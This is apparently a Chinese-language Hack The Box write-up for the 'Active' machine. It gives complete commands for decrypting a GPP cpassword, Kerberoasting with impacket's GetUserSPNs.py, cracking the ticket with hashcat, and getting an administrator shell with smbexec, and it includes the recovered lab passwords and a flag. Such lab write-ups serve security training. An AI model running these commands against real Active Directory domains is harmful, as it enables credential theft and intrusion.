---
title: "HTB · Active"
published: 2024-10-11T14:36:00.000+00:00
description: "开始思考，从哪儿开始看起呢？还是smba吧： 用smbclient简单看了一下，内容好像有点多，但是挂载到本地失败了，只能慢慢看了： 里面其实有东西的目录，应该就是这个目录了： 问了一下GPT，大概知道是用来记录组策略的，但是不知道有什么用"
category: "HTB"
tags: ["Windows", "域渗透"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

## 获取立足点

开始思考，从哪儿开始看起呢？还是smba吧：

![](./img-03.webp)

用smbclient简单看了一下，内容好像有点多，但是挂载到本地失败了，只能慢慢看了：

里面其实有东西的目录，应该就是这个目录了：

![](./img-04.webp)

问了一下GPT，大概知道是用来记录组策略的，但是不知道有什么用：

![](./img-05.webp)

发现疑似账号密码：

![](./img-06.webp)

这里其实是我的思考不够，其实我是知道这是普通账户，但是目标主机是域控的，但是我对这方面的知识不自信导致，我一直在尝试，通过这个账号密码来获取shell，并且这里的密码是加密的，需要解密：

gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ

密码为：GPPstillStandingStrong2k18

![](./img-07.webp)

使用该凭证再次登录smb:

![](./img-08.webp)

![](./img-09.webp)

登录后发现flag:

![](./img-10.webp)

## 提权

我尝试使用该凭证进行登录获取shell，但是发现都失败了，rpc拒绝或者相关smb目录没有写入权限；

![](./img-11.webp)

尝试获取其他立足点，其实我感觉这一步更像是域内提权枚举：

## kerberoasting

使用GetUserSPNs.py查询所有注册于用户下的spn:

python GetUserSPNs.py -dc-ip 10.10.10.100 active.htb/SVC_TGS:GPPstillStandingStrong2k18

![](./img-12.webp)

获取ST，保存为hashcat能爆破的格式：

python /home/kali/Desktop/HTB/impacket/examples/GetUserSPNs.py -dc-ip 10.10.10.100 active.htb/SVC_TGS:GPPstillStandingStrong2k18 -request -outputfile hash.txt

![](./img-13.webp)

爆破：

hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt --force

Ticketmaster1968

![](./img-14.webp)

smbexec:

python /usr/share/doc/python3-impacket/examples/smbexec.py active.htb/Administrator:Ticketmaster1968@10.10.10.100

![](./img-15.webp)

2ad2d3d25064e6511303bc5a1bb40ac4

![](./img-16.webp)